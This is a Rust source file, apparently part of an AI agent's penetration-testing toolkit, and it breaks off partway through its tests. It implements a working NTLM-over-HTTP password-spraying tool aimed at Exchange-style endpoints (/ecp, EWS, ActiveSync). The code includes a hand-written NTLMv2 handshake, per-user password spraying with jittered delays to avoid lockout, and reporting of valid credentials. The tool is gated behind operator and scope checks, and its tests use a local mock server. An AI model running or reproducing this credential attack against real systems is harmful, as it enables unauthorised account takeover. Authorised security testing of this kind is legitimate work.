

use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::time::Duration;

const MAX_USERS: usize = 50;
const DEFAULT_DELAY_MS: u64 = 1500;

const NEGOTIATE_UNICODE: u32 = 0x0000_0001;
const REQUEST_TARGET: u32 = 0x0000_0004;
const NEGOTIATE_NTLM: u32 = 0x0000_0200;
const NEGOTIATE_ALWAYS_SIGN: u32 = 0x0000_8000;
const NEGOTIATE_EXTENDED_SESSIONSECURITY: u32 = 0x0008_0000;
const NEGOTIATE_TARGET_INFO: u32 = 0x0080_0000;
const NEGOTIATE_VERSION: u32 = 0x0200_0000;
const NEGOTIATE_128: u32 = 0x2000_0000;
const NEGOTIATE_FLAGS: u32 = NEGOTIATE_UNICODE
    | REQUEST_TARGET
    | NEGOTIATE_NTLM
    | NEGOTIATE_ALWAYS_SIGN
    | NEGOTIATE_EXTENDED_SESSIONSECURITY
    | NEGOTIATE_TARGET_INFO
    | NEGOTIATE_128
    | NEGOTIATE_VERSION;

const MSV_AV_NB_DOMAIN_NAME: u16 = 2;
const MSV_AV_TIMESTAMP: u16 = 7;
const MSV_AV_EOL: u16 = 0;

pub(crate) fn utf16le(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

fn utf16le_to_string(bytes: &[u8]) -> String {
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    String::from_utf16_lossy(&units)
}

pub(crate) fn base64_decode(s: &str) -> anyhow::Result<Vec<u8>> {
    fn val(c: u8) -> Option<u8> {
        match c {
            b'A'..=b'Z' => Some(c - b'A'),
            b'a'..=b'z' => Some(c - b'a' + 26),
            b'0'..=b'9' => Some(c - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    }
    let bytes: Vec<u8> = s
        .bytes()
        .filter(|c| !c.is_ascii_whitespace() && *c != b'=')
        .collect();
    let mut out = Vec::with_capacity(bytes.len() * 3 / 4);
    for chunk in bytes.chunks(4) {
        if chunk.len() < 2 {
            anyhow::bail!("truncated base64 input");
        }
        let mut n: u32 = 0;
        for (i, &c) in chunk.iter().enumerate() {
            let v = val(c)
                .ok_or_else(|| anyhow::anyhow!("invalid base64 character `{}`", c as char))?;
            n |= (v as u32) << (18 - 6 * i);
        }
        let produced = chunk.len() * 3 / 4;
        out.extend_from_slice(&n.to_be_bytes()[1..1 + produced]);
    }
    Ok(out)
}

fn md4(data: &[u8]) -> [u8; 16] {
    const R2: [usize; 16] = [0, 4, 8, 12, 1, 5, 9, 13, 2, 6, 10, 14, 3, 7, 11, 15];
    const R3: [usize; 16] = [0, 8, 4, 12, 2, 10, 6, 14, 1, 9, 5, 13, 3, 11, 7, 15];
    let mut state: [u32; 4] = [0x6745_2301, 0xefcd_ab89, 0x98ba_dcfe, 0x1032_5476];
    let mut msg = data.to_vec();
    let bits = (data.len() as u64).wrapping_mul(8);
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bits.to_le_bytes());
    for block in msg.chunks_exact(64) {
        let mut x = [0u32; 16];
        for (i, w) in x.iter_mut().enumerate() {
            *w = u32::from_le_bytes(block[i * 4..i * 4 + 4].try_into().unwrap());
        }
        let (mut a, mut b, mut c, mut d) = (state[0], state[1], state[2], state[3]);
        for i in 0..16 {
            let f = (b & c) | (!b & d);
            let next = a
                .wrapping_add(f)
                .wrapping_add(x[i])
                .rotate_left([3, 7, 11, 19][i % 4]);
            (a, b, c, d) = (d, next, b, c);
        }
        for i in 0..16 {
            let f = (b & c) | (b & d) | (c & d);
            let next = a
                .wrapping_add(f)
                .wrapping_add(x[R2[i]])
                .wrapping_add(0x5a82_7999)
                .rotate_left([3, 5, 9, 13][i % 4]);
            (a, b, c, d) = (d, next, b, c);
        }
        for i in 0..16 {
            let f = b ^ c ^ d;
            let next = a
                .wrapping_add(f)
                .wrapping_add(x[R3[i]])
                .wrapping_add(0x6ed9_eba1)
                .rotate_left([3, 9, 11, 15][i % 4]);
            (a, b, c, d) = (d, next, b, c);
        }
        state[0] = state[0].wrapping_add(a);
        state[1] = state[1].wrapping_add(b);
        state[2] = state[2].wrapping_add(c);
        state[3] = state[3].wrapping_add(d);
    }
    let mut out = [0u8; 16];
    for (i, w) in state.iter().enumerate() {
        out[i * 4..i * 4 + 4].copy_from_slice(&w.to_le_bytes());
    }
    out
}

const MD5_K: [u32; 64] = [
    0xd76a_a478, 0xe8c7_b756, 0x2420_70db, 0xc1bd_ceee, 0xf57c_0faf, 0x4787_c62a, 0xa830_4613,
    0xfd46_9501, 0x6980_98d8, 0x8b44_f7af, 0xffff_5bb1, 0x895c_d7be, 0x6b90_1122, 0xfd98_7193,
    0xa679_438e, 0x49b4_0821, 0xf61e_2562, 0xc040_b340, 0x265e_5a51, 0xe9b6_c7aa, 0xd62f_105d,
    0x0244_1453, 0xd8a1_e681, 0xe7d3_fbc8, 0x21e1_cde6, 0xc337_07d6, 0xf4d5_0d87, 0x455a_14ed,
    0xa9e3_e905, 0xfcef_a3f8, 0x676f_02d9, 0x8d2a_4c8a, 0xfffa_3942, 0x8771_f681, 0x6d9d_6122,
    0xfde5_380c, 0xa4be_ea44, 0x4bde_cfa9, 0xf6bb_4b60, 0xbebf_bc70, 0x289b_7ec6, 0xeaa1_27fa,
    0xd4ef_3085, 0x0488_1d05, 0xd9d4_d039, 0xe6db_99e5, 0x1fa2_7cf8, 0xc4ac_5665, 0xf429_2244,
    0x432a_ff97, 0xab94_23a7, 0xfc93_a039, 0x655b_59c3, 0x8f0c_cc92, 0xffef_f47d, 0x8584_5dd1,
    0x6fa8_7e4f, 0xfe2c_e6e0, 0xa301_4314, 0x4e08_11a1, 0xf753_7e82, 0xbd3a_f235, 0x2ad7_d2bb,
    0xeb86_d391,
];

const MD5_S: [u32; 64] = [
    7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9,
    14, 20, 5, 9, 14, 20, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 6, 10, 15,
    21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21,
];

fn md5(data: &[u8]) -> [u8; 16] {
    let mut state: [u32; 4] = [0x6745_2301, 0xefcd_ab89, 0x98ba_dcfe, 0x1032_5476];
    let mut msg = data.to_vec();
    let bits = (data.len() as u64).wrapping_mul(8);
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bits.to_le_bytes());
    for block in msg.chunks_exact(64) {
        let mut x = [0u32; 16];
        for (i, w) in x.iter_mut().enumerate() {
            *w = u32::from_le_bytes(block[i * 4..i * 4 + 4].try_into().unwrap());
        }
        let (mut a, mut b, mut c, mut d) = (state[0], state[1], state[2], state[3]);
        for i in 0..64 {
            let (f, g) = match i {
                0..=15 => ((b & c) | (!b & d), i),
                16..=31 => ((d & b) | (!d & c), (5 * i + 1) % 16),
                32..=47 => (b ^ c ^ d, (3 * i + 5) % 16),
                _ => (c ^ (b | !d), (7 * i) % 16),
            };
            let tmp = d;
            d = c;
            c = b;
            b = b.wrapping_add(
                a.wrapping_add(f)
                    .wrapping_add(MD5_K[i])
                    .wrapping_add(x[g])
                    .rotate_left(MD5_S[i]),
            );
            a = tmp;
        }
        state[0] = state[0].wrapping_add(a);
        state[1] = state[1].wrapping_add(b);
        state[2] = state[2].wrapping_add(c);
        state[3] = state[3].wrapping_add(d);
    }
    let mut out = [0u8; 16];
    for (i, w) in state.iter().enumerate() {
        out[i * 4..i * 4 + 4].copy_from_slice(&w.to_le_bytes());
    }
    out
}

fn hmac_md5(key: &[u8], data: &[u8]) -> [u8; 16] {
    let mut k = [0u8; 64];
    if key.len() > 64 {
        k[..16].copy_from_slice(&md5(key));
    } else {
        k[..key.len()].copy_from_slice(key);
    }
    let mut ipad = [0x36u8; 64];
    let mut opad = [0x5cu8; 64];
    for i in 0..64 {
        ipad[i] ^= k[i];
        opad[i] ^= k[i];
    }
    let mut inner = ipad.to_vec();
    inner.extend_from_slice(data);
    let inner_hash = md5(&inner);
    let mut outer = opad.to_vec();
    outer.extend_from_slice(&inner_hash);
    md5(&outer)
}

fn nt_hash(password: &str) -> [u8; 16] {
    md4(&utf16le(password))
}

pub(crate) fn build_type1() -> Vec<u8> {
    let mut msg = Vec::with_capacity(32);
    msg.extend_from_slice(b"NTLMSSP\0");
    msg.extend_from_slice(&1u32.to_le_bytes());
    msg.extend_from_slice(&NEGOTIATE_FLAGS.to_le_bytes());
    msg
}

pub(crate) fn ntlmv2_hash_with_key(user: &str, domain: &str, key: &[u8; 16]) -> [u8; 16] {
    let identity = utf16le(&format!("{}{}", user.to_uppercase(), domain));
    hmac_md5(key, &identity)
}

pub(crate) fn ntlmv2_hash(user: &str, domain: &str, password: &str) -> [u8; 16] {
    ntlmv2_hash_with_key(user, domain, &nt_hash(password))
}

fn filetime_now() -> [u8; 8] {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default();
    let ft = (now.as_secs() + 11_644_473_600) * 10_000_000 + (now.subsec_nanos() / 100) as u64;
    ft.to_le_bytes()
}

fn client_nonce(attempt: usize) -> [u8; 8] {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .subsec_nanos() as u64;
    let mut n = nanos ^ ((attempt as u64) << 32) ^ (&nanos as *const u64 as u64);
    let mut out = [0u8; 8];
    for b in out.iter_mut() {
        n = n
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1_442_695_040_888_963_407);
        *b = (n >> 33) as u8;
    }
    out
}

fn av_pair_value<'a>(info: &'a [u8], id: u16) -> Option<&'a [u8]> {
    let mut rest = info;
    while rest.len() >= 4 {
        let av_id = u16::from_le_bytes(rest[..2].try_into().unwrap());
        let av_len = u16::from_le_bytes(rest[2..4].try_into().unwrap()) as usize;
        if 4 + av_len > rest.len() {
            return None;
        }
        if av_id == id {
            return Some(&rest[4..4 + av_len]);
        }
        rest = &rest[4 + av_len..];
    }
    None
}

pub(crate) struct Type2Challenge {
    pub(crate) challenge: [u8; 8],
    pub(crate) target_name: Vec<u8>,
    pub(crate) target_info: Vec<u8>,
    pub(crate) timestamp: Option<[u8; 8]>,
}

pub(crate) fn parse_type2(raw: &[u8]) -> anyhow::Result<Type2Challenge> {
    if raw.len() < 32 || raw[..8] != *b"NTLMSSP\0" {
        anyhow::bail!("not an NTLM type-2 message ({} bytes)", raw.len());
    }
    let msg_type = u32::from_le_bytes(raw[8..12].try_into().unwrap());
    if msg_type != 2 {
        anyhow::bail!("expected NTLM type-2 message, got type {msg_type}");
    }
    let field = |len_at: usize, off_at: usize| -> Vec<u8> {
        if raw.len() < len_at + 2 || raw.len() < off_at + 4 {
            return Vec::new();
        }
        let len = u16::from_le_bytes(raw[len_at..len_at + 2].try_into().unwrap()) as usize;
        let off = u32::from_le_bytes(raw[off_at..off_at + 4].try_into().unwrap()) as usize;
        if len == 0 || off + len > raw.len() {
            return Vec::new();
        }
        raw[off..off + len].to_vec()
    };
    let target_name = field(12, 16);
    let target_info = field(40, 44);
    let timestamp = av_pair_value(&target_info, MSV_AV_TIMESTAMP)
        .filter(|v| v.len() == 8)
        .map(|v| v.try_into().unwrap());
    Ok(Type2Challenge {
        challenge: raw[24..32].try_into().unwrap(),
        target_name,
        target_info,
        timestamp,
    })
}

pub(crate) fn target_domain(t2: &Type2Challenge) -> Option<String> {
    let raw = av_pair_value(&t2.target_info, MSV_AV_NB_DOMAIN_NAME)
        .map(|v| v.to_vec())
        .or_else(|| {
            if t2.target_name.is_empty() {
                None
            } else {
                Some(t2.target_name.clone())
            }
        });
    raw.filter(|r| !r.is_empty()).map(|r| utf16le_to_string(&r))
}

pub(crate) fn build_client_blob(timestamp: Option<[u8; 8]>, target_info: &[u8], attempt: usize) -> Vec<u8> {
    let mut blob = Vec::with_capacity(48);
    blob.extend_from_slice(&[0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
    blob.extend_from_slice(&timestamp.unwrap_or_else(filetime_now));
    blob.extend_from_slice(&client_nonce(attempt));
    blob.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
    if target_info.is_empty() {
        blob.extend_from_slice(&MSV_AV_EOL.to_le_bytes());
        blob.extend_from_slice(&0u16.to_le_bytes());
    } else {
        blob.extend_from_slice(target_info);
        if target_info.len() < 4 || target_info[target_info.len() - 4..] != [0, 0, 0, 0] {
            blob.extend_from_slice(&MSV_AV_EOL.to_le_bytes());
            blob.extend_from_slice(&0u16.to_le_bytes());
        }
    }
    blob
}

pub(crate) fn build_type3(
    user: &str,
    domain: &str,
    password: &str,
    challenge: &[u8; 8],
    blob: &[u8],
) -> Vec<u8> {
    build_type3_v2(
        user,
        domain,
        &ntlmv2_hash(user, domain, password),
        challenge,
        blob,
    )
}

pub(crate) fn build_type3_v2(
    user: &str,
    domain: &str,
    v2hash: &[u8; 16],
    challenge: &[u8; 8],
    blob: &[u8],
) -> Vec<u8> {
    let proof = hmac_md5(v2hash, &[challenge.as_slice(), blob].concat());
    let nt_response = [proof.as_slice(), blob].concat();
    let lm_response = vec![0u8; 24];
    let domain_b = utf16le(domain);
    let user_b = utf16le(user);
    let workstation_b = utf16le("lantern");

    let mut msg = Vec::with_capacity(72 + nt_response.len() + domain_b.len() + user_b.len() + 24);
    msg.extend_from_slice(b"NTLMSSP\0");
    msg.extend_from_slice(&3u32.to_le_bytes());
    let field = |msg: &mut Vec<u8>, len: usize| {
        msg.extend_from_slice(&(len as u16).to_le_bytes());
        msg.extend_from_slice(&(len as u16).to_le_bytes());
        msg.extend_from_slice(&0u32.to_le_bytes());
    };
    field(&mut msg, lm_response.len());
    field(&mut msg, nt_response.len());
    field(&mut msg, domain_b.len());
    field(&mut msg, user_b.len());
    field(&mut msg, workstation_b.len());
    field(&mut msg, 0);
    msg.extend_from_slice(&NEGOTIATE_FLAGS.to_le_bytes());
    msg.extend_from_slice(&[0x06, 0x00, 0x0b, 0x00, 0x00, 0x00, 0x00, 0x0f]);
    let place = |msg: &mut Vec<u8>, data: &[u8], off: usize| {
        let at = msg.len() as u32;
        msg[off + 4..off + 8].copy_from_slice(&at.to_le_bytes());
        msg.extend_from_slice(data);
    };
    place(&mut msg, &lm_response, 12);
    place(&mut msg, &nt_response, 20);
    place(&mut msg, &domain_b, 28);
    place(&mut msg, &user_b, 36);
    place(&mut msg, &workstation_b, 44);
    msg
}

pub(crate) fn extract_ntlm_challenge(headers: &reqwest::header::HeaderMap) -> Option<String> {
    for value in headers.get_all(reqwest::header::WWW_AUTHENTICATE) {
        let Ok(v) = value.to_str() else { continue };
        for part in v.split(',') {
            if let Some(rest) = part.trim().strip_prefix("NTLM ") {
                let token = rest.trim();
                if !token.is_empty() {
                    return Some(token.to_string());
                }
            }
        }
    }
    None
}

fn jitter_ms(base: u64, attempt: usize) -> u64 {
    if base == 0 {
        return 0;
    }
    let n = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .subsec_nanos() as u64;
    base + (n % 200) + attempt as u64 % 100
}

struct Attempt {
    user: String,
    password: String,
    hit: bool,
    detail: String,
}

async fn attempt_ntlm(
    ctx: &ToolCtx,
    url: &str,
    user: &str,
    pass: &str,
    attempt_no: usize,
) -> Attempt {
    let _ = ctx.note_network_op();
    let miss = |detail: String| Attempt {
        user: user.into(),
        password: pass.into(),
        hit: false,
        detail,
    };
    let parsed = match url.parse::<reqwest::Url>() {
        Ok(u) => u,
        Err(e) => return miss(format!("error: {e}")),
    };
    let mut first = reqwest::Request::new(reqwest::Method::GET, parsed.clone());
    *first.timeout_mut() = Some(Duration::from_secs(10));
    let resp = match ctx.send_http(first, false).await {
        Ok(r) => r,
        Err(e) => return miss(format!("error: {e}")),
    };
    let status1 = resp.response.status().as_u16();
    let Some(token) = extract_ntlm_challenge(resp.response.headers()) else {
        return miss(format!("HTTP {status1}: no WWW-Authenticate: NTLM challenge"));
    };
    let raw2 = match base64_decode(&token) {
        Ok(r) => r,
        Err(e) => return miss(format!("HTTP {status1}: type-2 decode failed: {e}")),
    };
    let type2 = match parse_type2(&raw2) {
        Ok(t) => t,
        Err(e) => return miss(format!("HTTP {status1}: {e}")),
    };
    let (supplied_domain, user_name) = match user.split_once('\\') {
        Some((d, u)) => (d.to_string(), u.to_string()),
        None => (String::new(), user.to_string()),
    };
    let domain = if supplied_domain.is_empty() {
        target_domain(&type2).unwrap_or_default()
    } else {
        supplied_domain
    };
    let blob = build_client_blob(type2.timestamp, &type2.target_info, attempt_no);
    let type3 = build_type3(&user_name, &domain, pass, &type2.challenge, &blob);
    let auth = format!("NTLM {}", super::browser_cdp::base64_encode(&type3));

    let mut second = reqwest::Request::new(reqwest::Method::GET, parsed);
    *second.timeout_mut() = Some(Duration::from_secs(10));
    match reqwest::header::HeaderValue::from_str(&auth) {
        Ok(v) => {
            second.headers_mut().insert(reqwest::header::AUTHORIZATION, v);
        }
        Err(e) => return miss(format!("error: {e}")),
    }
    let resp2 = match ctx.send_http(second, false).await {
        Ok(r) => r,
        Err(e) => return miss(format!("error: {e}")),
    };
    let status = resp2.response.status().as_u16();
    let hit = status == 200 || status == 302;
    Attempt {
        user: user.into(),
        password: pass.into(),
        hit,
        detail: format!(
            "HTTP {status} after NTLM type-3 (challenge {})",
            hex_short(&type2.challenge)
        ),
    }
}

fn hex_short(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

fn string_list(input: &serde_json::Value, key: &str) -> anyhow::Result<Vec<String>> {
    Ok(input
        .get(key)
        .and_then(|v| v.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|x| x.as_str().map(|s| s.to_string()))
                .collect()
        })
        .unwrap_or_default())
}

pub struct NtlmSpray;

impl Tool for NtlmSpray {
    fn name(&self) -> &'static str {
        "ntlm_spray"
    }

    fn description(&self) -> &'static str {
        "Operator-gated NTLM-over-HTTP password spray against an in-scope \
         endpoint that answers WWW-Authenticate: NTLM (EWS, /ecp, /Rpc, \
         /Microsoft-Server-ActiveSync). Full NTLMv2 handshake in pure Rust: \
         type-2 challenge parse, NTProofStr via HMAC-MD5 over the MD4 NT hash. \
         Spray shape is one password across ALL users before the next password \
         (one attempt per user per password = lockout-safe by construction), \
         users hard-capped at 50, delays jittered, stops on the first valid hit."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "url": {"type": "string", "description": "full in-scope URL of an NTLM-speaking endpoint"},
                "users": {"type": "array", "items": {"type": "string"}, "description": "usernames (max 50); `DOMAIN\\\\user` or bare name (domain taken from the type-2 target)"},
                "passwords": {"type": "array", "items": {"type": "string"}, "description": "candidate passwords, sprayed one at a time across all users"},
                "delay_ms": {"type": "integer", "description": "base delay between attempts, default 1500ms (jittered)"},
                "stop_on_first_hit": {"type": "boolean", "description": "stop the run on the first valid credential, default true"}
            },
            "required": ["url", "users", "passwords"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let url = super::str_field(&input, "url")?;
            ctx.check_scope(&url)?;
            let users = string_list(&input, "users")?;
            let passwords = string_list(&input, "passwords")?;
            if users.is_empty() || passwords.is_empty() {
                anyhow::bail!("provide non-empty `users` and `passwords` arrays");
            }
            if users.len() > MAX_USERS {
                anyhow::bail!(
                    "{n} user(s) exceeds the hard cap of {cap}; keep the spray \
                     lockout-safe (one attempt per user per password)",
                    n = users.len(),
                    cap = MAX_USERS,
                );
            }
            let stop_on_first_hit = input
                .get("stop_on_first_hit")
                .and_then(|v| v.as_bool())
                .unwrap_or(true);
            let delay_base = super::opt_u64(&input, "delay_ms", DEFAULT_DELAY_MS).clamp(0, 10_000);

            let total = users.len().saturating_mul(passwords.len());
            let mut results: Vec<serde_json::Value> = Vec::with_capacity(total);
            let mut hits: Vec<serde_json::Value> = Vec::new();
            let mut attempt_no = 0usize;
            'outer: for pass in &passwords {
                for user in &users {
                    let a = attempt_ntlm(ctx, &url, user, pass, attempt_no).await;
                    if a.hit {
                        hits.push(json!({"user": a.user, "password": a.password}));
                    }
                    results.push(json!({
                        "user": a.user, "password": a.password,
                        "hit": a.hit, "detail": a.detail,
                    }));
                    attempt_no += 1;
                    if stop_on_first_hit && a.hit {
                        break 'outer;
                    }
                    let delay = jitter_ms(delay_base, attempt_no);
                    if delay > 0 {
                        tokio::time::sleep(Duration::from_millis(delay)).await;
                    }
                }
            }
            let summary = format!(
                "ntlm_spray {url}: {}/{} attempt(s) over {} user(s) x {} password(s), {} hit(s)",
                results.len(),
                total,
                users.len(),
                passwords.len(),
                hits.len(),
            );
            Ok(ToolOutput::ok(
                summary,
                json!({
                    "url": url,
                    "attempts": results.len(),
                    "hits": hits,
                    "results": results,
                    "stop_on_first_hit": stop_on_first_hit,
                }),
            ))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::browser_cdp::base64_encode;
    use std::sync::{Arc, Mutex};

    const SERVER_CHALLENGE: [u8; 8] = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88];
    const SERVER_TIMESTAMP: [u8; 8] = [0x40, 0x54, 0x0d, 0x00, 0x34, 0x0a, 0xd2, 0x01];
    const TEST_DOMAIN: &str = "LAB";
    const TEST_PASSWORD: &str = "CorrectPassword";

    #[test]
    fn md4_known_vectors() {
        assert_eq!(
            md4(b""),
            [
                0x31, 0xd6, 0xcf, 0xe0, 0xd1, 0x6a, 0xe9, 0x31, 0xb7, 0x3c, 0x59, 0xd7, 0xe0,
                0xc0, 0x89, 0xc0
            ]
        );
        assert_eq!(
            md4(b"abc"),
            [
                0xa4, 0x48, 0x01, 0x7a, 0xaf, 0x21, 0xd8, 0x52, 0x5f, 0xc1, 0x0a, 0xe8, 0x7a,
                0xa6, 0x72, 0x9d
            ]
        );
    }

    #[test]
    fn ntlm_hash_matches_known_value() {
        assert_eq!(
            hex_short(&nt_hash("password")),
            "8846f7eaee8fb117ad06bdd830b7586c"
        );
    }

    #[test]
    fn ntlmv2_hash_matches_independently_computed_vector() {
        assert_eq!(
            hex_short(&ntlmv2_hash("User", "Domain", "Password")),
            "0c868a403bfd7a93a3001ef22ef02e3f"
        );
    }

    #[test]
    fn hmac_md5_rfc2202_vector() {
        let d = hmac_md5(&[0x0bu8; 16], b"Hi There");
        assert_eq!(hex_short(&d), "9294727a3638bb1c13f48ef8158bfc9d");
    }

    #[test]
    fn type2_parse_extracts_challenge_domain_and_timestamp() {
        let raw = build_type2_test(&SERVER_CHALLENGE, &SERVER_TIMESTAMP, TEST_DOMAIN);
        let t2 = parse_type2(&raw).unwrap();
        assert_eq!(t2.challenge, SERVER_CHALLENGE);
        assert_eq!(target_domain(&t2).as_deref(), Some(TEST_DOMAIN));
        assert_eq!(t2.timestamp, Some(SERVER_TIMESTAMP));
    }

    fn build_type2_test(challenge: &[u8; 8], timestamp: &[u8; 8], domain: &str) -> Vec<u8> {
        let target_name = utf16le(domain);
        let mut info = Vec::new();
        for (id, value) in [
            (MSV_AV_NB_DOMAIN_NAME, target_name.as_slice()),
            (MSV_AV_TIMESTAMP, timestamp.as_slice()),
            (MSV_AV_EOL, &[][..]),
        ] {
            info.extend_from_slice(&id.to_le_bytes());
            info.extend_from_slice(&(value.len() as u16).to_le_bytes());
            info.extend_from_slice(value);
        }
        let mut m = Vec::new();
        m.extend_from_slice(b"NTLMSSP\0");
        m.extend_from_slice(&2u32.to_le_bytes());
        m.extend_from_slice(&(target_name.len() as u16).to_le_bytes());
        m.extend_from_slice(&(target_name.len() as u16).to_le_bytes());
        m.extend_from_slice(&0u32.to_le_bytes());
        m.extend_from_slice(&NEGOTIATE_FLAGS.to_le_bytes());
        m.extend_from_slice(challenge);
        m.extend_from_slice(&[0u8; 8]);
        m.extend_from_slice(&(info.len() as u16).to_le_bytes());
        m.extend_from_slice(&0u16.to_le_bytes());
        m.extend_from_slice(&0u32.to_le_bytes());
        m.extend_from_slice(&[0x06, 0x00, 0x0b, 0x00, 0x00, 0x00, 0x00, 0x0f]);
        let name_pos = m.len() as u32;
        m[16..20].copy_from_slice(&name_pos.to_le_bytes());
        m.extend_from_slice(&target_name);
        let info_pos = m.len() as u32;
        m[44..48].copy_from_slice(&info_pos.to_le_bytes());
        m.extend_from_slice(&info);
        m
    }

    fn field(raw: &[u8], len_at: usize, off_at: usize) -> (usize, usize) {
        let len = u16::from_le_bytes(raw[len_at..len_at + 2].try_into().unwrap()) as usize;
        let off = u32::from_le_bytes(raw[off_at..off_at + 4].try_into().unwrap()) as usize;
        (len, off)
    }

    fn verify_type3(raw: &[u8]) -> bool {
        if raw.len() < 72 || raw[..8] != *b"NTLMSSP\0" {
            return false;
        }
        if u32::from_le_bytes(raw[8..12].try_into().unwrap()) != 3 {
            return false;
        }
        let (nt_len, nt_off) = field(raw, 20, 24);
        if nt_len < 16 || nt_off + nt_len > raw.len() || nt_off < 72 {
            return false;
        }
        let nt = &raw[nt_off..nt_off + nt_len];
        let (user_len, user_off) = field(raw, 36, 40);
        if user_off + user_len > raw.len() {
            return false;
        }
        let user = utf16le_to_string(&raw[user_off..user_off + user_len]);
        let (proof, blob) = nt.split_at(16);
        let v2 = hmac_md5(
            &nt_hash(TEST_PASSWORD),
            &utf16le(&format!("{}{}", user.to_uppercase(), TEST_DOMAIN)),
        );
        let expected = hmac_md5(&v2, &[SERVER_CHALLENGE.as_slice(), blob].concat());
        proof == expected.as_slice()
    }

    async fn spawn_ntlm_server() -> (
        String,
        Arc<Mutex<Vec<Vec<u8>>>>,
        tokio::task::JoinHandle<()>,
    ) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let captured: Arc<Mutex<Vec<Vec<u8>>>> = Arc::new(Mutex::new(Vec::new()));
        let captured_cl = captured.clone();
        let handle = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                let captured = captured_cl.clone();
                tokio::spawn(async move {
                    let mut buf = vec![0u8; 8192];
                    let mut req = Vec::new();
                    loop {
                        let n = sock.read(&mut buf).await.unwrap_or(0);
                        if n == 0 {
                            break;
                        }
                        req.extend_from_slice(&buf[..n]);
                        if req.windows(4).any(|w| w == b"\r\n\r\n") {
                            break;
                        }
                    }
                    let text = String::from_utf8_lossy(&req);
                    let mut token = None;
                    for line in text.lines() {
                        let lower = line.to_ascii_lowercase();
                        if let Some(rest) = lower.strip_prefix("authorization: ntlm ") {
                            let start = line.len() - rest.len();
                            token = Some(line[start..].trim().to_string());
                        }
                    }
                    let status = match token {
                        None => {
                            let type2 = build_type2_test(
                                &SERVER_CHALLENGE,
                                &SERVER_TIMESTAMP,
                                TEST_DOMAIN,
                            );
                            format!(
                                "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM {}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                                base64_encode(&type2)
                            )
                        }
                        Some(tok) => match base64_decode(&tok) {
                            Ok(t3) => {
                                captured.lock().unwrap().push(t3.clone());
                                if verify_type3(&t3) {
                                    "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                                        .to_string()
                                } else {
                                    "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                                        .to_string()
                                }
                            }
                            Err(_) => "HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_string(),
                        },
                    };
                    let _ = sock.write_all(status.as_bytes()).await;
                    let _ = sock.shutdown().await;
                });
            }
        });
        (
            format!("http://127.0.0.1:{port}/ecp"),
            captured,
            handle,
        )
    }

    #[tokio::test]
    async fn spray_finds_the_correct_password_and_stops() {
        let ctx = crate::tools::test_ctx();
        let (url, captured, server) = spawn_ntlm_server().await;
        let out = NtlmSpray
            .execute(
                json!({
                    "url": url,
                    "users": ["alice", "bob"],
                    "passwords": ["WrongPass", TEST_PASSWORD],
                    "delay_ms": 0,
                    "stop_on_first_hit": true
                }),
                &ctx,
            )
            .await
            .unwrap();
        server.abort();

        assert_eq!(out.data["attempts"], 3, "stop_on_first_hit must stop the run: {}", out.summary);
        assert_eq!(out.data["hits"].as_array().unwrap().len(), 1);
        assert_eq!(out.data["hits"][0]["user"], "alice");
        assert_eq!(out.data["hits"][0]["password"], TEST_PASSWORD);
        let results = out.data["results"].as_array().unwrap();
        assert!(!results[0]["hit"].as_bool().unwrap());
        assert!(!results[1]["hit"].as_bool().unwrap());
        assert!(results[2]["hit"].as_bool().unwrap());
        assert_eq!(results[2]["user"], "alice");
        assert_eq!(results[2]["password"], TEST_PASSWORD);
        assert!(results[2]["detail"].as_str().unwrap().contains("200"));

        let captured = captured.lock().unwrap();
        let t3 = captured.last().expect("server must have seen a type-3");
        assert_eq!(&t3[..8], b"NTLMSSP\0");
        assert_eq!(u32::from_le_bytes(t3[8..12].try_into().unwrap()), 3);
        assert_eq!(
            u32::from_le_bytes(t3[60..64].try_into().unwrap()),
            NEGOTIATE_FLAGS
        );
        let (lm_len, lm_off) = field(t3, 12, 16);
        let (nt_len, nt_off) = field(t3, 20, 24);
        let (dom_len, dom_off) = field(t3, 28, 32);
